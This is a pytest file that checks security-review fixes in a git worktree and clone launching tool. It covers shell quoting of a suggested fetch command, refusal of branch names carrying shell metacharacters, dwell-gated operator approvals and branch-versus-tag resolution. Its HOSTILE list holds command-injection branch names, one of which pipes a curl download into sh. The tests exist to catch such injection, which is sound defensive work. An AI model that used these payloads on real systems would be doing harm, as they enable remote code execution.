"""
Findings of the adversarial review of ``feat/easy-spinoff``, each with the test that
failed first (board task ``review-fixes``): what a requester-chosen value does when it
reaches the operator's shell or git, and what the operator's one press approves.

F1 and F3 (a session in place) are in ``test_spinoff_in_place.py``.
"""

from __future__ import annotations

import shlex
import time
from pathlib import Path
from typing import Any, cast
from unittest.mock import MagicMock

import pytest

from pptmstr import launchrequest
from pptmstr.bridge import Bridge
from pptmstr.gate.policy import Policy
from pptmstr.model import (
    Edit,
    HoldKind,
    InPlace,
    NewClone,
    NewWorktree,
    PendingApproval,
    RequestedWorktree,
    RequestHeld,
)
from pptmstr.ui import inbox, review
from tests.test_spinoff_holds import (
    _Deciding,
    hold,
    parked,
    pending_for,
)
from tests.test_spinoff_holds import (
    marks as marks,  # the fixture
)
from tests.test_spinoff_holds import (
    own as own,  # the fixture
)
from tests.test_spinoff_plan import (  # noqa: F401 - an autouse fixture, used by being here
    ROOT,
    _hermetic_git,
    _state,
    named,
)
from tests.test_spinoff_plan import (
    project as project,  # the fixture
)
from tests.test_spinoff_plan import (
    steward as steward,  # the fixture
)

pytestmark = pytest.mark.usefixtures("git_runs_no_configured_hook")

# The two names of the finding: valid to ``git check-ref-format --branch``, and each a
# command to the shell that runs a copied ``git fetch`` line.
HOSTILE = ["x;id>/tmp/p;#", "x$(curl${IFS}-s${IFS}h|sh)"]
PATH = "/home/me/.pptmstr/worktrees/pptmstr/feat-x"
# The words the fetch that brings a clone's branch back starts with: git checks every
# object it receives, and takes neither the clone's submodules nor its tags.
FETCH_WORDS = [
    "git",
    "-c",
    "transfer.fsckObjects=true",
    "fetch",
    "--no-recurse-submodules",
    "--no-tags",
]
FETCH_TEXT = "git -c transfer.fsckObjects=true fetch --no-recurse-submodules --no-tags"


def args(branch: str) -> dict[str, str]:
    return {"branch": branch, "task": "Build X.\nAll it needs.", "reason": "r"}


# -- F4: the fetch command is quoted, and a branch that needs it is refused ---------------------


@pytest.mark.parametrize("branch", HOSTILE)
def test_a_requested_branch_with_a_shell_metacharacter_is_refused_with_its_reason(
    branch: str,
) -> None:
    refused = launchrequest.stated(args(branch))
    assert isinstance(refused, str) and "branch must not hold a character a shell reads" in refused


@pytest.mark.parametrize("branch", ["feat/foundation-and-demo", "fix_1.2", "a+b,c=d", "ünï"])
def test_a_branch_of_ordinary_characters_is_still_taken(branch: str) -> None:
    assert isinstance(launchrequest.stated(args(branch)), launchrequest.Asked)


@pytest.mark.parametrize("branch", [*HOSTILE, "it's", 'a"b', "a`b`", "a\\b", "a!b"])
@pytest.mark.parametrize("path", [PATH, "/a b/$(x)/c;d"])
def test_the_fetch_command_is_one_word_per_argument(branch: str, path: str) -> None:
    """
    Read as a POSIX shell reads it, the line is the fetch (``FETCH_WORDS``), the path and
    the refspec, and nothing else. Read by ``shlex``, not run by ``sh``: a regression here
    would run the payload of the name under test.
    """
    assert shlex.split(launchrequest.fetch_command(path, branch)) == [
        *FETCH_WORDS,
        path,
        f"{branch}:{branch}",
    ]


@pytest.mark.parametrize("branch", HOSTILE)
def test_the_reply_that_names_a_clones_fetch_quotes_it(branch: str) -> None:
    said = launchrequest.reply(launchrequest.LaunchedClone("s", PATH, branch, "a" * 40, "/src/p"))
    assert launchrequest.fetch_command(PATH, branch) in said
    assert f"git fetch {PATH} {branch}:{branch}" not in said


def test_the_fetch_command_verifies_the_objects_it_brings_back() -> None:
    assert launchrequest.fetch_command(PATH, "feat/x") == f"{FETCH_TEXT} {PATH} feat/x:feat/x"


def test_the_reply_and_the_row_of_a_clone_show_the_fetch_with_its_fsck() -> None:
    said = launchrequest.reply(launchrequest.LaunchedClone("s", PATH, "feat/x", "a" * 40, "/src/p"))
    assert FETCH_TEXT in said
    plan = NewClone("/src/p", "feat/x", PATH, "a" * 40)
    lines = [text for _, text in inbox.clone_said(plan, None)]
    # The one line and the pane's sentence each carry the command whole.
    assert sum(FETCH_TEXT in text for text in lines) == 2


@pytest.mark.parametrize("branch", HOSTILE)
def test_the_row_of_a_clone_quotes_the_fetch_it_shows(branch: str) -> None:
    plan = NewClone("/src/p", branch, PATH, "a" * 40)
    lines = [text for _, text in inbox.clone_said(plan, None)]
    assert any(launchrequest.fetch_command(PATH, branch) in text for text in lines)
    assert not any(f"git fetch {PATH} {branch}:{branch}" in text for text in lines)


# -- F5: the one-press remedies approve a plan the row draws, and wait on it --------------------


def held_own(own: Path, steward: Path) -> tuple[RequestHeld, PendingApproval, dict[str, Any]]:
    args = named(own, policy="autonomous")
    held = hold(parked(_state(), steward, args))
    assert held.kind is HoldKind.OWN_REPO
    return held, pending_for(held, args), args


def edit_of(remedy: object) -> Edit:
    assert isinstance(remedy, Edit)
    return remedy


def test_the_held_row_draws_the_plan_each_press_would_approve(own: Path, steward: Path) -> None:
    held, pending, _ = held_own(own, steward)
    said = [text for _, text in inbox.request_said(pending)]

    rung = next(t for t in said if t.startswith("approve at permissive: "))
    assert isinstance(held.plan, NewWorktree)
    path, base = held.plan.path, held.plan.base
    # repository, base SHA, placement path, rung: one line.
    assert f"will make {path}, a worktree of {own}" in rung
    assert base[:12] in rung and "policy permissive, not sandboxed" in rung

    clone = next(t for t in said if t.startswith("approve as a separate clone"))
    assert f"will make a separate clone at {path}, a copy of {own}" in clone
    assert base[:12] in clone and "policy autonomous, sandboxed" in clone
    assert f"returns by {FETCH_TEXT}" in clone


def test_the_plan_beside_a_press_is_at_the_rung_the_press_sets(own: Path, steward: Path) -> None:
    """The park read autonomous; the plan shown for the press says what the press approves."""
    held, pending, args = held_own(own, steward)
    remedy = edit_of(held.remedy)
    (shown, plan), _other = review.remedy_plans(review.ReviewState(), pending, held)
    assert shown == remedy and not isinstance(plan, NewClone)
    assert isinstance(held.plan, RequestedWorktree) and held.plan.rung.asked is Policy.AUTONOMOUS
    assert isinstance(plan, RequestedWorktree)
    assert plan.rung.asked is Policy.PERMISSIVE and plan.rung.contained is False
    sent = launchrequest.stated({**args, **dict(remedy.set)})
    assert isinstance(sent, launchrequest.Asked) and sent.policy is plan.rung.asked


def test_a_hold_with_no_one_press_remedy_draws_no_plan(steward: Path) -> None:
    held = RequestHeld("r", HoldKind.REFUSED, Edit("name x", (("branch", "x"),)))
    said = [text for _, text in inbox.request_said(pending_for(held))]
    assert not any("will make" in t for t in said)


def test_the_press_is_refused_when_its_plan_was_never_drawn(own: Path, steward: Path) -> None:
    held, pending, _ = held_own(own, steward)
    for remedy in (held.remedy, held.alternative):
        rs, sink = review.ReviewState(), _Deciding()
        # The body has been on screen long enough; the plan has never been.
        rs.body_shown(review.INBOX, pending.id, 0, frame=1, now=time.monotonic() - 10.0)
        review.apply_remedy(cast(Bridge, sink), rs, pending, edit_of(remedy))
        assert not sink.decided
        assert rs.refusal is not None and rs.refusal.text == review.PLAN_TOO_SOON
        assert pending.id not in rs.edits  # nothing was edited either


def test_the_press_is_refused_until_the_plan_has_been_on_screen_for_the_dwell(
    own: Path, steward: Path
) -> None:
    held, pending, args = held_own(own, steward)
    remedy = edit_of(held.remedy)
    rs, sink = review.ReviewState(), _Deciding()
    (_, plan), _other = review.remedy_plans(rs, pending, held)
    now = 1000.0
    rs.body_shown(review.INBOX, pending.id, 0, frame=1, now=now - 10.0)
    rs.plan_shown(pending.id, remedy.label, plan, 1, now=now)

    review.apply_remedy(cast(Bridge, sink), rs, pending, remedy, clock=lambda: now + 0.1)
    assert not sink.decided and rs.refusal is not None
    assert rs.refusal.text == review.PLAN_TOO_SOON

    review.apply_remedy(cast(Bridge, sink), rs, pending, remedy, clock=lambda: now + 5.0)
    assert sink.decided[pending.id].edited_args == {**args, "policy": "permissive"}


def test_a_plan_drawn_with_a_gap_starts_its_run_again(own: Path, steward: Path) -> None:
    held, pending, _ = held_own(own, steward)
    remedy = edit_of(held.remedy)
    rs, sink = review.ReviewState(), _Deciding()
    (_, plan), _other = review.remedy_plans(rs, pending, held)
    rs.plan_shown(pending.id, remedy.label, plan, 1, now=0.0)
    rs.plan_shown(pending.id, remedy.label, plan, 9, now=100.0)  # frames 2 to 8 not drawn
    rs.body_shown(review.INBOX, pending.id, 0, frame=9, now=0.0)

    review.apply_remedy(cast(Bridge, sink), rs, pending, remedy, clock=lambda: 100.1)

    assert not sink.decided and rs.refusal is not None


def test_a_plan_that_is_no_longer_on_screen_is_not_a_plan_the_operator_saw(
    own: Path, steward: Path
) -> None:
    """Drawn long ago and not since: the panes' newest frame has moved on."""
    held, pending, _ = held_own(own, steward)
    remedy = edit_of(held.remedy)
    rs, sink = review.ReviewState(), _Deciding()
    (_, plan), _other = review.remedy_plans(rs, pending, held)
    rs.plan_shown(pending.id, remedy.label, plan, 1, now=0.0)
    rs.body_shown(review.INBOX, pending.id, 0, frame=50, now=0.0)

    review.apply_remedy(cast(Bridge, sink), rs, pending, remedy, clock=lambda: 100.0)

    assert not sink.decided and rs.refusal is not None


def test_the_other_plan_having_been_drawn_does_not_clear_this_press(
    own: Path, steward: Path
) -> None:
    held, pending, _ = held_own(own, steward)
    rs, sink = review.ReviewState(), _Deciding()
    (_, _rung), (clone_remedy, clone_plan) = review.remedy_plans(rs, pending, held)
    rs.body_shown(review.INBOX, pending.id, 0, frame=1, now=0.0)
    rs.plan_shown(pending.id, clone_remedy.label, clone_plan, 1, now=0.0)

    review.apply_remedy(cast(Bridge, sink), rs, pending, edit_of(held.remedy), clock=lambda: 100.0)
    assert not sink.decided

    review.apply_remedy(cast(Bridge, sink), rs, pending, clone_remedy, clock=lambda: 100.0)
    assert sink.decided[pending.id].edited_args["checkout"] == "clone"


def test_a_press_still_waits_on_the_body_after_the_plan(own: Path, steward: Path) -> None:
    """The plan's dwell is added to the body's, not instead of it."""
    held, pending, _ = held_own(own, steward)
    remedy = edit_of(held.remedy)
    rs, sink = review.ReviewState(), _Deciding()
    (_, plan), _other = review.remedy_plans(rs, pending, held)
    rs.plan_shown(pending.id, remedy.label, plan, 1, now=0.0)
    rs.body_shown(review.INBOX, pending.id, 0, frame=1, now=99.9)

    review.apply_remedy(cast(Bridge, sink), rs, pending, remedy, clock=lambda: 100.0)

    assert not sink.decided and rs.refusal is not None and rs.refusal.text == review.TOO_SOON


def test_the_row_reports_each_plan_it_draws_so_the_press_can_wait_on_it(
    monkeypatch: pytest.MonkeyPatch, own: Path, steward: Path
) -> None:
    """
    The wiring: drawing the resolution is what makes a plan counted as shown. Every line
    is reported inside the pane's clip rect, so each plan is drawn whole
    (``inbox._drawn_whole``); tests/test_approval_rows.py draws a cut one in real ImGui.
    """
    from types import SimpleNamespace

    from tests.conftest import draw_through

    held, pending, _ = held_own(own, steward)
    fake = MagicMock()
    fake.get_frame_count.return_value = 7
    fake.get_item_rect_min.return_value = SimpleNamespace(x=18.0, y=0.0)
    fake.get_item_rect_max.return_value = SimpleNamespace(x=600.0, y=16.0)
    clip = fake.get_window_draw_list.return_value
    clip.get_clip_rect_min.return_value = SimpleNamespace(x=0.0, y=0.0)
    clip.get_clip_rect_max.return_value = SimpleNamespace(x=1000.0, y=1000.0)
    draw_through(monkeypatch, fake)
    rs = review.ReviewState()

    inbox.request_resolution(rs, pending)

    shown = rs.plans_shown[pending.id]
    assert set(shown) == {edit_of(held.remedy).label, edit_of(held.alternative).label}
    assert all(frame == 7 for _, _, frame in shown.values())
    drawn = [c.args[1] for c in fake.text_colored.call_args_list if len(c.args) > 1]
    assert any(
        t.startswith("approve at permissive: policy permissive, not sandboxed; will make")
        for t in drawn
    )


def test_a_session_in_place_is_drawn_and_held_to_its_plan_too(own: Path, steward: Path) -> None:
    from tests.test_spinoff_in_place import here

    held = hold(parked(_state(), steward, here(own, policy="autonomous")))
    pending = pending_for(held, here(own, policy="autonomous"))
    said = [text for _, text in inbox.request_said(pending)]
    line = next(t for t in said if t.startswith("approve at permissive: "))
    assert f"will start a session in {own}" in line
    assert "policy permissive, not sandboxed" in line and "autonomous" not in line
    assert isinstance(held.plan, InPlace)


def test_a_plan_that_changed_since_it_was_drawn_is_not_the_plan_that_was_seen(
    own: Path, steward: Path
) -> None:
    """The label is the button's; what the press approves is the plan, which is compared."""
    import dataclasses

    held, pending, _ = held_own(own, steward)
    remedy = edit_of(held.remedy)
    rs, sink = review.ReviewState(), _Deciding()
    (_, plan), _other = review.remedy_plans(rs, pending, held)
    assert not isinstance(plan, NewClone)
    older = dataclasses.replace(plan, base="0" * 40)
    rs.plan_shown(pending.id, remedy.label, older, 1, now=0.0)
    rs.body_shown(review.INBOX, pending.id, 0, frame=1, now=0.0)

    review.apply_remedy(cast(Bridge, sink), rs, pending, remedy, clock=lambda: 100.0)

    assert not sink.decided and rs.refusal is not None
    assert rs.refusal.text == review.PLAN_TOO_SOON


# -- F6: a separate clone is reached only through the operator's press ---------------------------


@pytest.fixture
def bridge() -> Any:
    b = Bridge()
    b.start()
    try:
        yield b
    finally:
        b.stop()


def parked_through_the_gate(
    bridge: Bridge, args: dict[str, Any], decide: Any
) -> tuple[dict[str, Any], dict[str, Any]]:
    """
    Park a request on an attended session's real gate, let ``decide(pending)`` answer
    it, and return the row's arguments and what the gate released to the handler.
    """
    from pptmstr.driver import AgentSession
    from pptmstr.store import Store
    from tests.test_gate import TIMEOUT, decision_of, hook_input, pump

    store = Store()
    session = AgentSession(bridge, "task")
    session.announce()
    pump(store, bridge, lambda: bool(store.snapshot().nodes))
    task = bridge.submit(
        session._pre_tool_use(hook_input(launchrequest.QUALIFIED, **args), None, {})
    )
    pump(store, bridge, lambda: bool(store.snapshot().approvals))
    pending = store.snapshot().approvals[0]
    assert bridge.resolve(pending.id, decide(pending))
    out = task.result(timeout=TIMEOUT)
    assert decision_of(out) == "allow"
    return dict(pending.raw_args), dict(out["hookSpecificOutput"]["updatedInput"])


GUESSED = {
    "branch": "feat-x",
    "task": "Build X.\nAll it needs.",
    "reason": "r",
    "checkout": launchrequest.CLONE,
}


def test_a_checkout_the_requester_wrote_never_reaches_the_row_or_the_release(
    bridge: Bridge,
) -> None:
    """
    ``checkout`` is the operator's argument, and a requester that guesses it gets what a
    requester that omitted it gets: the row's call and the gate's record of what the
    agent asked (``_asked``) carry no such key, so the own-repository hold is judged on
    the request it is.
    """
    from pptmstr.bridge import Decision

    on_row, released = parked_through_the_gate(
        bridge, GUESSED, lambda p: Decision(approved=True, seen_at=1.0)
    )

    assert "checkout" not in on_row
    assert "checkout" not in released
    assert "checkout" not in released[launchrequest.ASKED_KEY]


def test_a_checkout_the_operator_added_on_the_row_is_released_and_stamped_edited(
    bridge: Bridge,
) -> None:
    from pptmstr.bridge import Decision

    def press(pending: PendingApproval) -> Decision:
        edited = {**pending.raw_args, "checkout": launchrequest.CLONE}
        return Decision(approved=True, edited_args=edited, seen_at=1.0)

    on_row, released = parked_through_the_gate(bridge, GUESSED, press)

    assert "checkout" not in on_row
    assert released["checkout"] == launchrequest.CLONE
    assert released["_edited"] is True
    assert "checkout" not in released[launchrequest.ASKED_KEY]


def test_a_request_the_row_never_edited_is_not_stamped_edited(bridge: Bridge) -> None:
    from pptmstr.bridge import Decision

    _, released = parked_through_the_gate(
        bridge, GUESSED, lambda p: Decision(approved=True, edited_args=dict(p.raw_args), seen_at=1)
    )

    assert released["_edited"] is False


def release_of_a_clone(
    own: Path, steward: Path, monkeypatch: pytest.MonkeyPatch, tmp_path: Path, *, edited: bool
) -> tuple[Any, list[Any]]:
    import asyncio

    from pptmstr import app
    from pptmstr.gate.policy import Policy
    from pptmstr.launchrequest import Requester
    from tests.test_spinoff_clone import RID, clone_args, homed

    homed(monkeypatch, tmp_path)
    state = _state()
    args = clone_args(own)
    assert not isinstance(parked(state, steward, args), RequestHeld)
    launched: list[Any] = []

    async def go(state: Any, spec: Any, shape: Any, origin: str) -> Any:
        launched.append(spec)
        return app.LaunchStarted("sess-new")

    monkeypatch.setattr(app, "_go", go)
    state.pool = object()
    asked = launchrequest.stated(args)
    assert isinstance(asked, launchrequest.Asked)
    requester = Requester(ROOT, Policy.STRICT, False, str(steward))
    planned = app._plan_requested(
        state, RID, launchrequest.checkout_of(requester, asked), asked.branch, None, asked.checkout
    )
    assert not isinstance(planned, str), planned
    request = launchrequest.Request(
        id=RID,
        requester=requester,
        asked=asked,
        approval=launchrequest.ByOperator(seen_at=1.0, edited=edited),
        asked_args=dict(args),
        at=2.0,
        planned=planned,
    )
    return asyncio.run(app._launch_from_request(state, request)), launched


def test_the_release_refuses_a_clone_the_operator_did_not_edit_in(
    own: Path, steward: Path, monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    outcome, launched = release_of_a_clone(own, steward, monkeypatch, tmp_path, edited=False)

    assert isinstance(outcome, launchrequest.Refused), outcome
    assert "operator" in outcome.reason and "separate clone" in outcome.reason
    assert launched == []


def test_the_release_launches_a_clone_the_operator_edited_in(
    own: Path, steward: Path, monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    outcome, launched = release_of_a_clone(own, steward, monkeypatch, tmp_path, edited=True)

    assert isinstance(outcome, launchrequest.LaunchedClone), outcome
    assert len(launched) == 1


def test_a_requester_that_guesses_checkout_is_held_for_pptmstrs_own_repository_as_any_other(
    bridge: Bridge, own: Path, steward: Path
) -> None:
    """
    Through the gate and the shell's park measurement: the guess is not a way past the
    own-repository hold, which is the hold with both of its remedies.
    """
    import functools

    from pptmstr import app
    from pptmstr.driver import AgentSession
    from pptmstr.store import Store
    from tests.test_gate import hook_input, pump

    state = _state()
    store = Store()
    session = AgentSession(bridge, "task", cwd=str(steward))
    session.measure_request = functools.partial(app._measure_request, state)
    session.announce()
    pump(store, bridge, lambda: bool(store.snapshot().nodes))
    args = {**named(own, policy="autonomous"), "checkout": launchrequest.CLONE}
    bridge.submit(session._pre_tool_use(hook_input(launchrequest.QUALIFIED, **args), None, {}))
    pump(store, bridge, lambda: bool(store.snapshot().approvals))

    resolved = store.snapshot().approvals[0].resolved

    assert isinstance(resolved, RequestHeld) and resolved.kind is HoldKind.OWN_REPO
    assert resolved.remedy is not None and resolved.alternative is not None


# -- F8: a remedy names a branch as the branch, not as any ref of that name ----------------------


def shadowed(project: Path) -> tuple[str, str]:
    """
    ``main`` the branch, and a tag named ``main`` on the commit before it: a bare ``main``
    is the tag to ``git rev-parse`` (``refs/tags/`` is tried before ``refs/heads/``).
    """
    from tests.test_spinoff_plan import commit, git

    older = git(project, "rev-parse", "HEAD")
    git(project, "tag", "main", older)
    return older, commit(project, "newer.txt")


def test_the_uncommitted_remedy_names_the_branch_and_not_a_tag_of_that_name(
    steward: Path, project: Path
) -> None:
    from pptmstr import worktree

    older, newer = shadowed(project)
    (project / "a.txt").write_text("changed\n")
    held = hold(_parked_plain(steward, named(project)))
    assert isinstance(held.remedy, Edit)
    field, base = held.remedy.set[0]
    assert field == "base"
    assert worktree.resolve_base(str(project), base) == newer != older
    assert worktree.resolve_base(str(project), "main") == older  # what the bare name was
    assert held.remedy.label == "leave them behind: base main"


def test_the_stacking_remedy_names_the_branch_and_not_a_tag_of_that_name(
    steward: Path, project: Path, tmp_path: Path
) -> None:
    from pptmstr import worktree
    from tests.test_spinoff_plan import commit, git

    placed = tmp_path.resolve() / "home" / ".pptmstr" / "worktrees" / "example-project"
    where = placed / "feat-x"
    git(project, "worktree", "add", "-q", "-b", "feat-x", str(where))
    newer = commit(where, "b.txt")
    git(project, "tag", "feat-x", git(project, "rev-parse", "main"))
    # Placed elsewhere, so that it is held and the remedy is the way to stack on it.
    astray = placed.parent / "somewhere-else" / "w"
    git(project, "worktree", "add", "-q", "-b", "stray", str(astray))
    git(project, "tag", "stray", git(project, "rev-parse", "main"))
    newest = commit(astray, "c.txt")

    held = hold(_parked_plain(steward, named(astray)))

    assert held.kind is HoldKind.WORKTREE_AS_REPO and isinstance(held.remedy, Edit)
    base = dict(held.remedy.set)["base"]
    assert worktree.resolve_base(str(project), base) == newest
    assert newer != newest


def _parked_plain(steward: Path, args: dict[str, Any]) -> Any:
    from tests.test_spinoff_plan import park

    return park(_state(), steward, args)
